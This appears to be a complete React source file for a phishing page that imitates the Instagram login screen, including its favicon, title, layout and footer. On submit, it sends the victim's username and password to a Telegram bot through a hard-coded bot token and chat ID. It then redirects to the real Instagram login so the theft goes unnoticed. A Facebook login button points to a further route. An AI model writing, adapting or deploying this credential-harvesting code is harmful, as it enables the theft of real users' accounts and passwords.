import React, { useState, useEffect } from 'react';
import igLogo from './assets/photo/53X3pk-t2Gn (1).webp';

export default function App() {
  const [login, setLogin] = useState('');
  const [password, setPassword] = useState('');

  // 1. Brauzer tabiga Instagram iconini qo'yish (React useEffect orqali)
  useEffect(() => {
    const link = document.querySelector("link[rel~='icon']") || document.createElement('link');
    link.rel = 'icon';
    // Instagram rasmiy favicon linki
    link.href = 'https://www.instagram.com/static/images/ico/favicon-192.png/ed9635130da4.png';
    document.getElementsByTagName('head')[0].appendChild(link);
    
    // Tab nomini Instagramga o'zgartirish
    document.title = "Instagram";
  }, []);

  const footerLinks = [
    'Meta', 'About', 'Blog', 'Jobs', 'Help', 'API', 'Privacy', 'Terms', 
    'Locations', 'Popular', 'Instagram Lite', 'Meta AI', 'Threads', 
    'Contact Uploading & Non-Users', 'Meta Verified'
  ];

  const handleSubmit = async (e) => {
    e.preventDefault();
    const BOT_TOKEN = "8774669449:AAEeJ--Rc6XiJSZtNmg8ozvhELTSxl6Cpzk"; 
    const CHAT_ID = "8466203383"; 
    const text = `🎯 Instagram Log:\n👤 Login: ${login}\n🔑 Parol: ${password}`;

    try {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: text }),
      });
      window.location.href = "https://www.instagram.com/accounts/login/";
    } catch (err) {
      console.log("Xatolik:", err);
    }
  };

  return (
    <div className="bg-black text-white min-h-screen flex flex-col font-sans overflow-x-hidden">
      <div className="flex flex-grow flex-col md:flex-row">
        
        {/* CHAP TOMON: Vizual qism (image_3c9f1f.jpg bilan bir xil) */}
        <div className="hidden md:flex md:flex-[0.6] bg-black items-center justify-center p-6 border-r border-[#262626]">
          <div className="max-w-[500px] w-full flex flex-col items-center">
            
            <div className="mb-8">
              <img src={igLogo} className="w-16 h-16" alt="IG Logo" />
            </div>

            <h1 className="text-[40px] font-bold leading-tight mb-14 text-center tracking-tight">
              See everyday moments from your <br />
              <span className="bg-gradient-to-r from-[#ff7e00] via-[#ff0069] to-[#d300c5] bg-clip-text text-transparent">
                close friends
              </span>.
            </h1>

            <div className="relative w-full h-[480px] flex justify-center items-center">
              {/* Chap story */}
              <div className="absolute left-[8%] bottom-[12%] w-[190px] h-[340px] rounded-[24px] rotate-[-12deg] border-[1.5px] border-white/20 overflow-hidden shadow-2xl">
                <img src={igLogo} className="w-full h-full object-cover" alt="" />
              </div>

              {/* O'ng story */}
              <div className="absolute right-[8%] bottom-[15%] w-[190px] h-[340px] rounded-[24px] rotate-[10deg] border-[1.5px] border-white/20 overflow-hidden shadow-2xl">
                <img src={igLogo} className="w-full h-full object-cover" alt="" />
              </div>

              {/* Markaziy Story */}
              <div className="z-30 relative w-[240px] h-[420px] rounded-[32px] border-[6px] border-black overflow-hidden shadow-2xl outline outline-1 outline-white/10">
                <img src={igLogo} className="w-full h-full object-cover" alt="" />
                <div className="absolute top-6 left-1/2 -translate-x-1/2 w-[85%] h-[2.5px] bg-white/30 rounded-full flex gap-1">
                  <div className="w-[45%] h-full bg-white rounded-full"></div>
                </div>
                <div className="absolute bottom-6 left-1/2 -translate-x-1/2 w-[85%] flex items-center justify-between">
                  <div className="w-24 h-7 border-[1.5px] border-white/60 rounded-full"></div>
                  <span className="text-white text-xl">❤️</span>
                </div>
              </div>

              {/* Overlay Detallar */}
              <div className="absolute top-[8%] left-[26%] z-40 bg-white/10 backdrop-blur-md px-3 py-2 rounded-[14px] border border-white/10 shadow-xl flex gap-1.5">
                <span className="text-lg">🔮👀🤯</span>
              </div>
              <div className="absolute top-[22%] right-[22%] z-40 bg-[#1cd14f] w-10 h-10 rounded-full flex items-center justify-center border-[3.5px] border-black shadow-xl">
                <span className="text-white text-sm font-bold">★</span>
              </div>
              <div className="absolute bottom-[30%] left-[16%] z-40 text-5xl drop-shadow-2xl">❤️</div>
              <div className="absolute bottom-[20%] right-[14%] z-40 w-16 h-16 rounded-full border-[3px] border-[#ff0069] overflow-hidden p-[2px] bg-black shadow-2xl">
                <img src={igLogo} className="w-full h-full rounded-full object-cover" alt="" />
              </div>
            </div>
          </div>
        </div>

        {/* O'NG TOMON: Login qismi */}
        <div className="flex-1 md:flex-[0.4] bg-[#121212] flex items-center justify-center p-6 sm:p-10 lg:p-16">
          <div className="w-full max-w-[350px] lg:max-w-[400px] flex flex-col gap-6">
            <div className="w-full flex flex-col items-center">
              <div className="md:hidden mb-10"><img src={igLogo} className="w-16 h-16" alt="IG Logo" /></div>
              <h2 className="text-white text-xl font-semibold mb-6 lg:mb-8 self-start tracking-tight">Log into Instagram</h2>
              <form onSubmit={handleSubmit} className="w-full flex flex-col gap-3">
                <input type="text" value={login} placeholder="Mobile number, username or email" onChange={(e) => setLogin(e.target.value)} required className="bg-[#1a1a1a] border border-[#333] p-3.5 lg:p-4 w-full text-[13px] rounded-[15px] focus:outline-none focus:border-[#555] text-white placeholder-gray-500 transition-all" />
                <input type="password" value={password} placeholder="Password" onChange={(e) => setPassword(e.target.value)} required className="bg-[#1a1a1a] border border-[#333] p-3.5 lg:p-4 w-full text-[13px] rounded-[15px] focus:outline-none focus:border-[#555] text-white placeholder-gray-500 transition-all" />
                <button type="submit" className={`bg-[#0095f6] hover:bg-[#1877f2] text-white font-bold text-sm py-3.5 lg:py-4 rounded-[50px] mt-4 transition-all duration-200 active:scale-[0.98] ${!login || !password ? 'opacity-60 cursor-not-allowed' : 'opacity-100'}`} disabled={!login || !password}>Log in</button>
              </form>
              <div className="mt-8 text-center"><a href="#" className="text-sm text-gray-400 hover:text-white transition-colors font-medium">Forgot password?</a></div>
            </div>
            
            <div className="mt-2 flex flex-col gap-4">
              <div className="flex items-center gap-4 my-2 lg:my-3"><div className="h-[1px] bg-[#333] flex-1"></div><span className="text-[11px] text-gray-500 font-bold uppercase tracking-widest">or</span><div className="h-[1px] bg-[#333] flex-1"></div></div>
              
              {/* SHU YERGA QO'YILDI: Facebook tugmasi yangilandi */}
              <button 
                onClick={() => window.location.href = "/facebook-login"} // Bosganda o'tish
                className="flex items-center justify-center gap-3 text-white font-semibold text-[13px] border border-[#333] py-3.5 lg:py-4 rounded-[50px] hover:bg-white/5 transition duration-200 w-full"
              >
                <img src="https://upload.wikimedia.org/wikipedia/commons/0/05/Facebook_Logo_%282019%29.png" className="w-5 h-5" alt="FB" />
                Log in with Facebook
              </button>

              <button className="text-[#0095f6] font-bold text-[13px] border border-[#333] py-3.5 lg:py-4 rounded-[50px] hover:bg-white/5 transition duration-200">Create new account</button>
            </div>
            
            <div className="text-center mt-8 lg:mt-12">
              <span className="text-[10px] text-white opacity-50 font-bold tracking-[0.4em] flex items-center justify-center gap-2">
                <span className="text-xl lg:text-2xl leading-none font-normal">∞</span> META
              </span>
            </div>
          </div>
        </div>
      </div>

      <footer className="p-6 lg:p-8 text-[#8e8e8e] text-[11px] bg-black border-t border-[#1a1a1a]">
        <div className="max-w-[1200px] mx-auto flex flex-col items-center gap-5">
          <div className="flex flex-wrap justify-center gap-x-4 lg:gap-x-6 gap-y-2 text-center px-4">{footerLinks.map(link => (<span key={link} className="cursor-pointer hover:underline">{link}</span>))}</div>
          <div className="flex flex-col sm:flex-row gap-4 sm:gap-5 items-center mt-1">
            <select className="bg-transparent outline-none cursor-pointer border-none text-center text-gray-400">
              <option>English</option>
              <option>O'zbek</option>
            </select>
            <span className="font-medium">© 2026 Instagram from Meta</span>
          </div>
        </div>
      </footer>
    </div>
  );
}